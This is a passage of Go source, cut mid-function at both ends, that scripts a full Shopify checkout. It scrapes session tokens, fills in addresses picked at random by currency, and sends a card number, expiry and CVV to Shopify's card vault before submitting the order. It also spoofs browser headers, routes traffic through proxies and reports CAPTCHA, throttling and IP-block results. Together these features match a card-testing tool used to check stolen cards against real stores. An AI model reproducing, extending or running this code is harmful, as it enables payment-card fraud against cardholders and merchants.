	chkReq, err := http.NewRequestWithContext(ctx, "POST", checkoutURLTarget, nil)
	if err != nil {
		return false, err.Error(), gateway, totalPrice, currency
	}
	for k, v := range checkoutHeaders {
		chkReq.Header.Set(k, v)
	}
	for _, c := range cookies {
		chkReq.AddCookie(c)
	}

	chkResp, err := client.Do(chkReq)
	if err != nil {
		return false, "NETWORK_ERROR", gateway, totalPrice, currency
	}
	addCookies(&cookies, chkResp.Cookies())
	chkFinalURL := chkResp.Request.URL.String()
	chkBytes, _ := io.ReadAll(chkResp.Body)
	chkResp.Body.Close()
	text := string(chkBytes)

	attemptTokenMatch := regexp.MustCompile(`/checkouts/cn/([^/?]+)`).FindStringSubmatch(chkFinalURL)
	attemptToken := ""
	if len(attemptTokenMatch) > 1 {
		attemptToken = attemptTokenMatch[1]
	} else {
		uParts := strings.Split(chkFinalURL, "/")
		attemptToken = strings.Split(uParts[len(uParts)-1], "?")[0]
	}
	if attemptToken == "" || attemptToken == "checkout" {
		return false, "Attempt token not found in checkout URL", gateway, totalPrice, currency
	}

	sst := chkResp.Header.Get("X-Checkout-One-Session-Token")
	if sst == "" {
		sst = chkResp.Header.Get("x-checkout-one-session-token")
	}
	if sst == "" {
		sst = extractBetween(text, `name="serialized-sessionToken" content="&quot;`, `&quot;`)
		if sst == "" {
			sst = extractBetween(text, `name="serialized-sessionToken" content="`, `"`)
		}
		if sst == "" {
			sst = extractBetween(text, `"serializedSessionToken":"`, `"`)
		}
		if sst == "" {
			sst = extractBetween(text, `data-session-token="`, `"`)
		}
		if sst == "" {
			sst = extractBetween(text, `"sessionToken":"`, `"`)
		}
	}

	if strings.Contains(strings.ToLower(chkFinalURL), "login") {
		return false, "Site requires login!", gateway, totalPrice, currency
	}

	queueToken := extractBetween(text, `queueToken&quot;:&quot;`, `&quot;`)
	if queueToken == "" {
		queueToken = extractBetween(text, `"queueToken":"`, `"`)
	}
	var transformerFingerprintV2 interface{}
	stableId := extractBetween(text, `stableId&quot;:&quot;`, `&quot;`)
	if stableId == "" {
		stableId = extractBetween(text, `"stableId":"`, `"`)
	}

	merch := extractBetween(text, `ProductVariantMerchandise/`, `&quot;`)
	if merch == "" {
		merch = extractBetween(text, `ProductVariantMerchandise/`, `&q`)
	}
	if merch == "" {
		merch = extractBetween(text, `"merchandiseId":"gid://shopify/ProductVariantMerchandise/`, `"`)
	}
	if merch == "" {
		merch = variantID
	}

	if strings.Contains(text, `currencyCode&quot;:&quot;`) {
		c := extractBetween(text, `currencyCode&quot;:&quot;`, `&quot;`)
		if c != "" {
			currency = c
		}
	} else if strings.Contains(text, `"currencyCode":"`) {
		c := extractBetween(text, `"currencyCode":"`, `"`)
		if c != "" {
			currency = c
		}
	}

	ccyKey := C2C[strings.ToUpper(currency)]
	if ccyKey != "" && ccyKey != countryCode {
		if entries, ok := book[ccyKey]; ok && len(entries) > 0 {
			loc := entries[rand.Intn(len(entries))]
			countryCode = loc.CountryCode
			phone = loc.Phone
			street = loc.Address1
			city = loc.City
			state = loc.ZoneCode
			sZip = loc.PostalCode
		}
	}

	subtotal := extractBetween(text, `subtotalBeforeTaxesAndShipping&quot;:{&quot;value&quot;:{&quot;amount&quot;:&quot;`, `&quot;`)
	if subtotal == "" {
		subtotal = extractBetween(text, `"subtotalBeforeTaxesAndShipping":{"value":{"amount":"`, `"`)
	}
	if subtotal == "" {
		m := regexp.MustCompile(`"price":\s*"([\d.]+)"`).FindStringSubmatch(text)
		if len(m) > 1 {
			subtotal = m[1]
		} else {
			subtotal = "0.01"
		}
	}

	unescapedText := strings.ReplaceAll(text, `&quot;`, `"`)
	unescapedText = strings.ReplaceAll(unescapedText, `&amp;`, `&`)
	unescapedText = strings.ReplaceAll(unescapedText, `&#39;`, `'`)

	buildID := ""
	buildMatch := regexp.MustCompile(`"commitSha"\s*:\s*"([a-f0-9]{40})"`).FindStringSubmatch(unescapedText)
	if len(buildMatch) > 1 {
		buildID = buildMatch[1]
	}

	sourceToken := extractBetween(text, `name="serialized-sourceToken" content="`, `"`)
	if sourceToken != "" {
		sourceToken = strings.Trim(strings.ReplaceAll(sourceToken, `&quot;`, ""), `"`)
	}

	identSig := extractBetween(text, `checkoutCardsinkCallerIdentificationSignature&quot;:&quot;`, `&quot;`)

	if sst == "" {
		return false, "Failed to get session token", gateway, totalPrice, currency
	}

	headers["shopify-checkout-client"] = "checkout-web/1.0"
	headers["shopify-checkout-source"] = fmt.Sprintf(`id="%s", type="cn"`, attemptToken)
	headers["x-checkout-one-session-token"] = sst
	headers["sec-fetch-dest"] = "empty"
	headers["sec-fetch-mode"] = "cors"
	headers["sec-fetch-site"] = "same-origin"

	if buildID != "" {
		headers["x-checkout-web-build-id"] = buildID
		headers["x-checkout-web-deploy-stage"] = "production"
		headers["x-checkout-web-server-handling"] = "fast"
		headers["x-checkout-web-server-rendering"] = "yes"
	}
	if sourceToken != "" {
		headers["x-checkout-web-source-id"] = sourceToken
	}

	params := map[string]string{"operationName": "Proposal"}

	sidVal := stableId
	if sidVal == "" {
		sidVal = "1"
	}

	var deliveryLines []interface{}
	var noDeliveryRequired []interface{}

	if !requiresShipping {
		deliveryLines = []interface{}{}
		noDeliveryRequired = []interface{}{map[string]interface{}{"stableId": sidVal}}
	} else {
		deliveryLines = []interface{}{
			map[string]interface{}{
				"destination": map[string]interface{}{
					"partialStreetAddress": map[string]interface{}{
						"address1":    street,
						"address2":    address2,
						"city":        city,
						"countryCode": countryCode,
						"postalCode":  sZip,
						"firstName":   firstName,
						"lastName":    lastName,
						"zoneCode":    state,
						"phone":       phone,
					},
				},
				"selectedDeliveryStrategy": map[string]interface{}{
					"deliveryStrategyMatchingConditions": map[string]interface{}{
						"estimatedTimeInTransit": map[string]interface{}{"any": true},
						"shipments":              map[string]interface{}{"any": true},
					},
					"options": map[string]interface{}{},
				},
				"targetMerchandiseLines": map[string]interface{}{"any": true},
				"deliveryMethodTypes":    []string{"SHIPPING"},
				"expectedTotalPrice":     map[string]interface{}{"any": true},
				"destinationChanged":     true,
			},
		}
		noDeliveryRequired = []interface{}{}
	}

	jsonData := map[string]interface{}{
		"query": queryProposalShipping,
		"variables": map[string]interface{}{
			"sessionInput": map[string]interface{}{"sessionToken": sst},
			"queueToken":   queueToken,
			"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
			"delivery": map[string]interface{}{
				"deliveryLines":         deliveryLines,
				"noDeliveryRequired":    noDeliveryRequired,
				"useProgressiveRates":   false,
				"supportsSplitShipping": true,
			},
			"deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
			"merchandise": map[string]interface{}{
				"merchandiseLines": []interface{}{
					map[string]interface{}{
						"stableId": sidVal,
						"merchandise": map[string]interface{}{
							"productVariantReference": map[string]interface{}{
								"id":                fmt.Sprintf("gid://shopify/ProductVariantMerchandise/%s", merch),
								"variantId":         fmt.Sprintf("gid://shopify/ProductVariant/%s", variantID),
								"properties":        []interface{}{},
								"sellingPlanId":     nil,
								"sellingPlanDigest": nil,
							},
						},
						"quantity":             map[string]interface{}{"items": map[string]interface{}{"value": 1}},
						"expectedTotalPrice":   map[string]interface{}{"value": map[string]interface{}{"amount": subtotal, "currencyCode": currency}},
						"lineComponentsSource": nil,
						"lineComponents":       []interface{}{},
					},
				},
			},
			"payment": map[string]interface{}{
				"totalAmount":  map[string]interface{}{"any": true},
				"paymentLines": []interface{}{},
				"billingAddress": map[string]interface{}{
					"streetAddress": map[string]interface{}{
						"address1":    "",
						"city":        "",
						"countryCode": countryCode,
						"lastName":    "",
						"zoneCode":    state,
						"phone":       "",
					},
				},
			},
			"buyerIdentity": map[string]interface{}{
				"customer":          map[string]interface{}{"presentmentCurrency": currency, "countryCode": countryCode},
				"email":             email,
				"emailChanged":      false,
				"phoneCountryCode":  countryCode,
				"marketingConsent":  []interface{}{map[string]interface{}{"email": map[string]interface{}{"value": email}}},
				"shopPayOptInPhone": map[string]interface{}{"countryCode": countryCode},
				"rememberMe":        false,
			},
			"tip": map[string]interface{}{"tipLines": []interface{}{}},
			"taxes": map[string]interface{}{
				"proposedAllocations":           nil,
				"proposedTotalAmount":           map[string]interface{}{"value": map[string]interface{}{"amount": "0", "currencyCode": currency}},
				"proposedTotalIncludedAmount":   nil,
				"proposedMixedStateTotalAmount": nil,
				"proposedExemptions":            []interface{}{},
			},
			"note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
			"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
			"nonNegotiableTerms":    nil,
			"scriptFingerprint": map[string]interface{}{
				"signature":             nil,
				"signatureUuid":         nil,
				"lineItemScriptChanges": []interface{}{},
				"paymentScriptChanges":  []interface{}{},
				"shippingScriptChanges": []interface{}{},
			},
			"optionalDuties":           map[string]interface{}{"buyerRefusesDuties": false},
			"transformerFingerprintV2": transformerFingerprintV2,
		},
		"operationName": "Proposal",
	}

	uParsed, _ := url.Parse(ourl)
	graphqlURL := fmt.Sprintf("https://%s/checkouts/unstable/graphql", uParsed.Host)

	var reqOK bool
	var respText string
	for i := 0; i < 2; i++ {
		reqOK, respText, _ = makeGraphQLRequest(ctx, client, &cookies, graphqlURL, params, headers, jsonData, 1)
		trimmed := strings.TrimSpace(respText)
		if trimmed != "" && !strings.HasPrefix(strings.ToLower(trimmed), "<") && !strings.HasPrefix(strings.ToLower(trimmed), "<!d") {
			break
		}
		if i == 0 {
			time.Sleep(1 * time.Second)
		}
	}

	if !reqOK {
		return false, fmt.Sprintf("Request failed: %s", respText), gateway, totalPrice, currency
	}
	if isCaptchaRequired(respText) {
		return false, "CAPTCHA_REQUIRED", gateway, totalPrice, currency
	}
	if strings.TrimSpace(respText) == "" {
		return false, "Empty response from site (Proposal step)", gateway, totalPrice, currency
	}
	rtStripped := strings.TrimSpace(respText)
	if strings.HasPrefix(strings.ToLower(rtStripped), "<!doctype") || strings.HasPrefix(strings.ToLower(rtStripped), "<html") || strings.HasPrefix(strings.ToLower(rtStripped), "<?xml") {
		return false, "Site returned HTML block page (rate-limited or IP blocked)", gateway, totalPrice, currency
	}

	var respJSON map[string]interface{}
	if err := json.Unmarshal([]byte(respText), &respJSON); err != nil {
		return false, fmt.Sprintf("Invalid JSON response: %s", err.Error()), gateway, totalPrice, currency
	}

	if errs, ok := respJSON["errors"].([]interface{}); ok && len(errs) > 0 {
		var errorMsgs []string
		for _, e := range errs {
			if eMap, ok := e.(map[string]interface{}); ok {
				if msg, ok := eMap["message"].(string); ok {
					errorMsgs = append(errorMsgs, msg)
				}
			}
		}
		return false, fmt.Sprintf("GraphQL Error: %s", strings.Join(errorMsgs, "; ")), gateway, totalPrice, currency
	}

	dataVal, ok := respJSON["data"].(map[string]interface{})
	if !ok || dataVal == nil {
		return false, "No data in proposal response", gateway, totalPrice, currency
	}
	sessVal, ok := dataVal["session"].(map[string]interface{})
	if !ok || sessVal == nil {
		return false, "Session is null", gateway, totalPrice, currency
	}
	negVal, ok := sessVal["negotiate"].(map[string]interface{})
	if !ok || negVal == nil {
		return false, "Negotiate returned null", gateway, totalPrice, currency
	}
	resVal, ok := negVal["result"].(map[string]interface{})
	if !ok || resVal == nil {
		return false, "Result is null", gateway, totalPrice, currency
	}

	resType, _ := resVal["__typename"].(string)
	if resType == "CheckpointDenied" {
		return false, "Checkpoint Denied", gateway, totalPrice, currency
	}
	for throttleRetry := 0; resType == "Throttled" && throttleRetry < 2; throttleRetry++ {
		pollAfter := pollAfterSeconds(resVal)
		if pollAfter <= 0 || pollAfter > 15 {
			break
		}
		if qt, okQ := resVal["queueToken"].(string); okQ && qt != "" {
			queueToken = qt
		}
		time.Sleep(time.Duration(pollAfter * float64(time.Second)))
		if okR, tR, _ := makeGraphQLRequest(ctx, client, &cookies, graphqlURL, params, headers, jsonData, 1); okR {
			var jR map[string]interface{}
			if json.Unmarshal([]byte(tR), &jR) == nil {
				if dataR, okD := jR["data"].(map[string]interface{}); okD && dataR != nil {
					if sessR, okS := dataR["session"].(map[string]interface{}); okS && sessR != nil {
						if negR, okN := sessR["negotiate"].(map[string]interface{}); okN && negR != nil {
							resVal, _ = negR["result"].(map[string]interface{})
						}
					}
				}
			}
			resType, _ = resVal["__typename"].(string)
		}
	}
	if resType == "Throttled" {
		return false, "Throttled", gateway, totalPrice, currency
	}
	if resType == "NegotiationResultFailed" {
		return false, "Negotiation failed", gateway, totalPrice, currency
	}

	checkpointData = resVal["checkpointData"]
	if qt, ok := resVal["queueToken"].(string); ok && qt != "" {
		queueToken = qt
	}

	sellerProposal, ok := resVal["sellerProposal"].(map[string]interface{})
	if !ok || sellerProposal == nil {
		return false, "Seller proposal is null", gateway, totalPrice, currency
	}

	if tf, ok := sellerProposal["transformerFingerprintV2"]; ok && tf != nil {
		transformerFingerprintV2 = tf
		if vMap, ok := jsonData["variables"].(map[string]interface{}); ok {
			vMap["transformerFingerprintV2"] = transformerFingerprintV2
		}
	}

	deliveryData, _ := sellerProposal["delivery"].(map[string]interface{})
	runningTotalData, _ := sellerProposal["runningTotal"].(map[string]interface{})
	if runningTotalData == nil {
		return false, "No runningTotal in sellerProposal", gateway, totalPrice, currency
	}
	if valMap, ok := runningTotalData["value"].(map[string]interface{}); ok {
		if amt, ok := valMap["amount"].(string); ok {
			runningTotal = amt
		}
	}

	deliveryStrategy := ""
	shippingAmount := 0.0

	if deliveryData == nil {
		if requiresShipping {
			return false, "No delivery data in proposal", gateway, totalPrice, currency
		}
	} else {
		delLines, _ := deliveryData["deliveryLines"].([]interface{})
		if len(delLines) > 0 {
			if dlMap, ok := delLines[0].(map[string]interface{}); ok {
				availStrats, _ := dlMap["availableDeliveryStrategies"].([]interface{})
				if len(availStrats) > 0 {
					if asMap, ok := availStrats[0].(map[string]interface{}); ok {
						if h, ok := asMap["handle"].(string); ok {
							deliveryStrategy = h
						}
						if amtMap, ok := asMap["amount"].(map[string]interface{}); ok {
							if valMap, ok := amtMap["value"].(map[string]interface{}); ok {
								if aStr, ok := valMap["amount"].(string); ok {
									if f, err := strconv.ParseFloat(aStr, 64); err == nil {
										shippingAmount = f
									}
								}
							}
						}
					}
				}
			}
		}
	}

	taxAmount := 0.0
	if taxData, ok := sellerProposal["tax"].(map[string]interface{}); ok && taxData != nil {
		if tTyp, _ := taxData["__typename"].(string); tTyp == "FilledTaxTerms" {
			if totTax, ok := taxData["totalTaxAmount"].(map[string]interface{}); ok {
				if valMap, ok := totTax["value"].(map[string]interface{}); ok {
					if aStr, ok := valMap["amount"].(string); ok {
						if f, err := strconv.ParseFloat(aStr, 64); err == nil {
							taxAmount = f
						}
					}
				}
			}
		}
	}

	paymentIdentifier := ""
	if payData, ok := sellerProposal["payment"].(map[string]interface{}); ok && payData != nil {
		if payLines, ok := payData["availablePaymentLines"].([]interface{}); ok {
			for _, line := range payLines {
				if lMap, ok := line.(map[string]interface{}); ok {
					if pm, ok := lMap["paymentMethod"].(map[string]interface{}); ok {
						pName, _ := pm["name"].(string)
						pIdent, _ := pm["paymentMethodIdentifier"].(string)
						if pName != "" || pIdent != "" {
							paymentIdentifier = pIdent
							if extName, _ := pm["extensibilityDisplayName"].(string); extName != "" {
								gateway = extName
							} else if pName != "" {
								gateway = pName
							}

							runFloat, _ := strconv.ParseFloat(runningTotal, 64)
							totalPrice = fmt.Sprintf("%.2f", runFloat+shippingAmount+taxAmount)
							break
						}
					}
				}
			}
		}
	}

	if paymentIdentifier == "" {
		return false, "No valid payment method found", gateway, totalPrice, currency
	}

	// Delivery proposal
	vMap := jsonData["variables"].(map[string]interface{})
	jsonData["query"] = queryProposalDelivery
	vMap["queueToken"] = queueToken

	delMap := vMap["delivery"].(map[string]interface{})
	if !requiresShipping {
		delMap["deliveryLines"] = []interface{}{
			map[string]interface{}{
				"selectedDeliveryStrategy": map[string]interface{}{
					"deliveryStrategyMatchingConditions": map[string]interface{}{
						"estimatedTimeInTransit": map[string]interface{}{"any": true},
						"shipments":              map[string]interface{}{"any": true},
					},
					"options": map[string]interface{}{},
				},
				"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": sidVal}}},
				"deliveryMethodTypes":    []string{"NONE"},
				"expectedTotalPrice":     map[string]interface{}{"any": true},
				"destinationChanged":     true,
			},
		}
		delMap["noDeliveryRequired"] = []interface{}{}
	} else {
		delMap["deliveryLines"] = []interface{}{
			map[string]interface{}{
				"destination": map[string]interface{}{
					"partialStreetAddress": map[string]interface{}{
						"address1":    street,
						"address2":    address2,
						"city":        city,
						"countryCode": countryCode,
						"postalCode":  sZip,
						"firstName":   firstName,
						"lastName":    lastName,
						"zoneCode":    state,
						"phone":       phone,
					},
				},
				"selectedDeliveryStrategy": map[string]interface{}{
					"deliveryStrategyByHandle": map[string]interface{}{
						"handle":             deliveryStrategy,
						"customDeliveryRate": false,
					},
					"options": map[string]interface{}{},
				},
				"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": sidVal}}},
				"expectedTotalPrice": map[string]interface{}{
					"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", shippingAmount), "currencyCode": currency},
				},
				"destinationChanged": false,
			},
		}
	}

	payMap := vMap["payment"].(map[string]interface{})
	payMap["billingAddress"] = map[string]interface{}{
		"streetAddress": map[string]interface{}{
			"address1":    street,
			"address2":    address2,
			"city":        city,
			"countryCode": countryCode,
			"postalCode":  sZip,
			"firstName":   firstName,
			"lastName":    lastName,
			"zoneCode":    state,
			"phone":       phone,
		},
	}
	taxesMap := vMap["taxes"].(map[string]interface{})
	taxesMap["proposedTotalAmount"] = map[string]interface{}{
		"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", taxAmount), "currencyCode": currency},
	}
	buyerMap := vMap["buyerIdentity"].(map[string]interface{})
	buyerMap["shopPayOptInPhone"] = map[string]interface{}{
		"number":      phone,
		"countryCode": countryCode,
	}

	_, respTextD2, _ := makeGraphQLRequest(ctx, client, &cookies, graphqlURL, params, headers, jsonData, 1)
	if isCaptchaRequired(respTextD2) {
		return false, "CAPTCHA_REQUIRED on delivery proposal", gateway, totalPrice, currency
	}
	var d2JSON map[string]interface{}
	if err := json.Unmarshal([]byte(respTextD2), &d2JSON); err == nil {
		if d2Val, ok := d2JSON["data"].(map[string]interface{}); ok {
			if s2Val, ok := d2Val["session"].(map[string]interface{}); ok {
				if n2Val, ok := s2Val["negotiate"].(map[string]interface{}); ok {
					if r2Val, ok := n2Val["result"].(map[string]interface{}); ok {
						if qt, ok := r2Val["queueToken"].(string); ok && qt != "" {
							queueToken = qt
						}
						if sp2, ok := r2Val["sellerProposal"].(map[string]interface{}); ok {
							if tf, ok := sp2["transformerFingerprintV2"]; ok && tf != nil {
								transformerFingerprintV2 = tf
							}
						}
					}
				}
			}
		}
	}

	mesInt, _ := strconv.Atoi(mes)
	anoInt, _ := strconv.Atoi(ano)
	vaultPayload := map[string]interface{}{
		"credit_card": map[string]interface{}{
			"number":             cc,
			"month":              mesInt,
			"year":               anoInt,
			"verification_value": cvv,
			"start_month":        nil,
			"start_year":         nil,
			"issue_number":       "",
			"name":               fmt.Sprintf("%s %s", firstName, lastName),
		},
		"payment_session_scope": uParsed.Host,
	}

	vaultHeaders := map[string]string{
		"Content-Type":             "application/json",
		"Accept":                   "application/json",
		"Accept-Language":          acceptLang,
		"Origin":                   "https://checkout.pci.shopifyinc.com",
		"Referer":                  "https://checkout.pci.shopifyinc.com/build/a8e4a94/number-ltr.html?identifier=&locationURL=", // per-build dir
		"User-Agent":               profile.UserAgent,
		"sec-fetch-dest":           "empty",
		"sec-fetch-mode":           "cors",
		"sec-fetch-site":           "same-origin",
		"sec-fetch-storage-access": "active",
	}
	if profile.SecChUa != "" {
		vaultHeaders["sec-ch-ua"] = profile.SecChUa
		vaultHeaders["sec-ch-ua-mobile"] = profile.SecChUaMobile
		vaultHeaders["sec-ch-ua-platform"] = profile.SecChUaPlatform
	}
	if identSig != "" {
		vaultHeaders["shopify-identification-signature"] = identSig
		vaultHeaders["x-checkout-cardsink-caller-identification-signature"] = identSig
	}

	vaultBody, _ := json.Marshal(vaultPayload)
	valClient := createVaultClient(proxy)
	vReq, err := http.NewRequestWithContext(ctx, "POST", "https://checkout.pci.shopifyinc.com/sessions", bytes.NewReader(vaultBody))
	if err != nil {
		return false, fmt.Sprintf("Unable to get payment token: %s", err.Error()), gateway, totalPrice, currency
	}
	for k, v := range vaultHeaders {
		vReq.Header.Set(k, v)
	}

	vResp, err := valClient.Do(vReq)
	if err != nil {
		return false, fmt.Sprintf("Unable to get payment token: %s", err.Error()), gateway, totalPrice, currency
	}
	vBytes, _ := io.ReadAll(vResp.Body)
	vResp.Body.Close()
	valClient.CloseIdleConnections()

	var tokenData map[string]interface{}
	_ = json.Unmarshal(vBytes, &tokenData)
	token, _ := tokenData["id"].(string)
	if token == "" {
		return false, "Unable to get payment token", gateway, totalPrice, currency
	}

	// SubmitForCompletion preparation
	var submitDelivery map[string]interface{}
	if !requiresShipping {
		submitDelivery = map[string]interface{}{
			"deliveryLines": []interface{}{
				map[string]interface{}{
					"selectedDeliveryStrategy": map[string]interface{}{
						"deliveryStrategyMatchingConditions": map[string]interface{}{
							"estimatedTimeInTransit": map[string]interface{}{"any": true},
							"shipments":              map[string]interface{}{"any": true},
						},
						"options": map[string]interface{}{},
					},
					"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": sidVal}}},
					"deliveryMethodTypes":    []string{"NONE"},
					"expectedTotalPrice":     map[string]interface{}{"any": true},
					"destinationChanged":     true,
				},
			},
			"noDeliveryRequired":    []interface{}{},
			"useProgressiveRates":   false,
			"supportsSplitShipping": true,
		}
	} else {
		submitDelivery = map[string]interface{}{
			"deliveryLines": []interface{}{
				map[string]interface{}{
					"destination": map[string]interface{}{
						"streetAddress": map[string]interface{}{
							"address1":    street,
							"address2":    address2,
							"city":        city,
							"countryCode": countryCode,
							"postalCode":  sZip,
							"firstName":   firstName,
							"lastName":    lastName,
							"zoneCode":    state,
							"phone":       phone,
						},
					},
					"selectedDeliveryStrategy": map[string]interface{}{
						"deliveryStrategyByHandle": map[string]interface{}{
							"handle":             deliveryStrategy,
							"customDeliveryRate": false,
						},
						"options": map[string]interface{}{"phone": phone},
					},
					"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": sidVal}}},
					"deliveryMethodTypes":    []string{"SHIPPING"},
					"expectedTotalPrice": map[string]interface{}{
						"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", shippingAmount), "currencyCode": currency},
					},
					"destinationChanged": false,
				},
			},
			"noDeliveryRequired":    []interface{}{},
			"useProgressiveRates":   true,
			"supportsSplitShipping": true,
		}
	}

	submitVariables := map[string]interface{}{
		"input": map[string]interface{}{
			"sessionInput":         map[string]interface{}{"sessionToken": sst},
			"queueToken":           queueToken,
			"discounts":            map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
			"delivery":             submitDelivery,
			"deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
			"merchandise": map[string]interface{}{
				"merchandiseLines": []interface{}{
					map[string]interface{}{
						"stableId": sidVal,
						"merchandise": map[string]interface{}{
							"productVariantReference": map[string]interface{}{
								"id":                fmt.Sprintf("gid://shopify/ProductVariantMerchandise/%s", merch),
								"variantId":         fmt.Sprintf("gid://shopify/ProductVariant/%s", variantID),
								"properties":        []interface{}{},
								"sellingPlanId":     nil,
								"sellingPlanDigest": nil,
							},
						},
						"quantity":             map[string]interface{}{"items": map[string]interface{}{"value": 1}},
						"expectedTotalPrice":   map[string]interface{}{"any": true},
						"lineComponentsSource": nil,
						"lineComponents":       []interface{}{},
					},
				},
			},
			"payment": map[string]interface{}{
				"totalAmount": map[string]interface{}{"any": true},
				"paymentLines": []interface{}{
					map[string]interface{}{
						"paymentMethod": map[string]interface{}{
							"directPaymentMethod": map[string]interface{}{
								"paymentMethodIdentifier": paymentIdentifier,
								"sessionId":               token,
								"billingAddress": map[string]interface{}{
									"streetAddress": map[string]interface{}{
										"address1":    street,
										"address2":    address2,
										"city":        city,
										"countryCode": countryCode,
										"postalCode":  sZip,
										"firstName":   firstName,
										"lastName":    lastName,
										"zoneCode":    state,
										"phone":       phone,
									},
								},
								"cardSource": nil,
							},
						},
						"amount": map[string]interface{}{"any": true},
						"dueAt":  nil,
					},
				},
				"billingAddress": map[string]interface{}{
					"streetAddress": map[string]interface{}{
						"address1":    street,
						"address2":    address2,
						"city":        city,
						"countryCode": countryCode,
						"postalCode":  sZip,
						"firstName":   firstName,
						"lastName":    lastName,
						"zoneCode":    state,
						"phone":       phone,
					},
				},
			},
			"buyerIdentity": map[string]interface{}{
				"customer":          map[string]interface{}{"presentmentCurrency": currency, "countryCode": countryCode},
				"email":             email,
				"emailChanged":      false,
				"phoneCountryCode":  countryCode,
				"marketingConsent":  []interface{}{map[string]interface{}{"email": map[string]interface{}{"value": email}}},
				"shopPayOptInPhone": map[string]interface{}{"number": phone, "countryCode": countryCode},
				"rememberMe":        false,
			},
			"taxes": map[string]interface{}{
				"proposedAllocations":           nil,
				"proposedTotalAmount":           map[string]interface{}{"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", taxAmount), "currencyCode": currency}},
				"proposedTotalIncludedAmount":   nil,
				"proposedMixedStateTotalAmount": nil,
				"proposedExemptions":            []interface{}{},
			},
			"tip":                   map[string]interface{}{"tipLines": []interface{}{}},
			"note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
			"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
			"nonNegotiableTerms":    nil,
			"optionalDuties":        map[string]interface{}{"buyerRefusesDuties": false},
			"scriptFingerprint": map[string]interface{}{
				"signature":             nil,
				"signatureUuid":         nil,
				"lineItemScriptChanges": []interface{}{},
				"paymentScriptChanges":  []interface{}{},
				"shippingScriptChanges": []interface{}{},
			},
			"cartMetafields": []interface{}{},
		},
		"attemptToken": attemptToken,
		"metafields":   []interface{}{},
		"analytics":    map[string]interface{}{"requestUrl": chkFinalURL},
	}

	if checkpointData != nil {
		if inp, ok := submitVariables["input"].(map[string]interface{}); ok {
			inp["checkpointData"] = checkpointData
		}
	}

	submitJSONData := map[string]interface{}{
		"query":         mutationSubmit,
		"variables":     submitVariables,
		"operationName": "SubmitForCompletion",
	}

	// Helper closures
	repropAndSubmit := func() (bool, string, string) {
		if !requiresShipping {
			dfd := map[string]interface{}{
				"query": queryProposalShipping,
				"variables": map[string]interface{}{
					"sessionInput": map[string]interface{}{"sessionToken": sst},
					"queueToken":   queueToken,
					"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
					"delivery": map[string]interface{}{
						"deliveryLines": []interface{}{
							map[string]interface{}{
								"selectedDeliveryStrategy": map[string]interface{}{
									"deliveryStrategyMatchingConditions": map[string]interface{}{
										"estimatedTimeInTransit": map[string]interface{}{"any": true},
										"shipments":              map[string]interface{}{"any": true},
									},
									"options": map[string]interface{}{},
								},
								"targetMerchandiseLines": map[string]interface{}{"any": true},
								"deliveryMethodTypes":    []string{"NONE"},
								"expectedTotalPrice":     map[string]interface{}{"any": true},
								"destinationChanged":     true,
							},
						},
						"noDeliveryRequired":    []interface{}{},
						"useProgressiveRates":   false,
						"supportsSplitShipping": true,
					},
					"deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
					"merchandise":          jsonData["variables"].(map[string]interface{})["merchandise"],
					"payment": map[string]interface{}{
						"totalAmount":  map[string]interface{}{"any": true},
						"paymentLines": []interface{}{},
						"billingAddress": map[string]interface{}{
							"streetAddress": map[string]interface{}{"address1": "", "city": "", "countryCode": countryCode, "lastName": "", "zoneCode": state, "phone": ""},
						},
					},
					"buyerIdentity":            jsonData["variables"].(map[string]interface{})["buyerIdentity"],
					"tip":                      map[string]interface{}{"tipLines": []interface{}{}},
					"taxes":                    map[string]interface{}{"proposedAllocations": nil, "proposedTotalAmount": map[string]interface{}{"value": map[string]interface{}{"amount": "0", "currencyCode": currency}}, "proposedTotalIncludedAmount": nil, "proposedMixedStateTotalAmount": nil, "proposedExemptions": []interface{}{}},
					"note":                     map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
					"localizationExtension":    map[string]interface{}{"fields": []interface{}{}},
					"nonNegotiableTerms":       nil,
					"scriptFingerprint":        map[string]interface{}{"signature": nil, "signatureUuid": nil, "lineItemScriptChanges": []interface{}{}, "paymentScriptChanges": []interface{}{}, "shippingScriptChanges": []interface{}{}},
					"optionalDuties":           map[string]interface{}{"buyerRefusesDuties": false},
					"transformerFingerprintV2": transformerFingerprintV2,
				},
				"operationName": "Proposal",
			}
			_, dt, _ := makeGraphQLRequest(ctx, client, &cookies, graphqlURL, map[string]string{"operationName": "Proposal"}, headers, dfd, 1)
			newQt := queueToken
			var dj map[string]interface{}
			if err := json.Unmarshal([]byte(dt), &dj); err == nil {
				if r, ok := dj["data"].(map[string]interface{})["session"].(map[string]interface{})["negotiate"].(map[string]interface{})["result"].(map[string]interface{}); ok {
					if q, ok := r["queueToken"].(string); ok && q != "" {
						newQt = q
					}
				}
			}

			dsv := map[string]interface{}{
				"input": map[string]interface{}{
					"sessionInput":          map[string]interface{}{"sessionToken": sst},
					"queueToken":            newQt,
					"discounts":             map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
					"delivery":              submitDelivery,
					"merchandise":           submitVariables["input"].(map[string]interface{})["merchandise"],
					"payment":               submitVariables["input"].(map[string]interface{})["payment"],
					"buyerIdentity":         submitVariables["input"].(map[string]interface{})["buyerIdentity"],
					"taxes":                 submitVariables["input"].(map[string]interface{})["taxes"],
					"tip":                   submitVariables["input"].(map[string]interface{})["tip"],
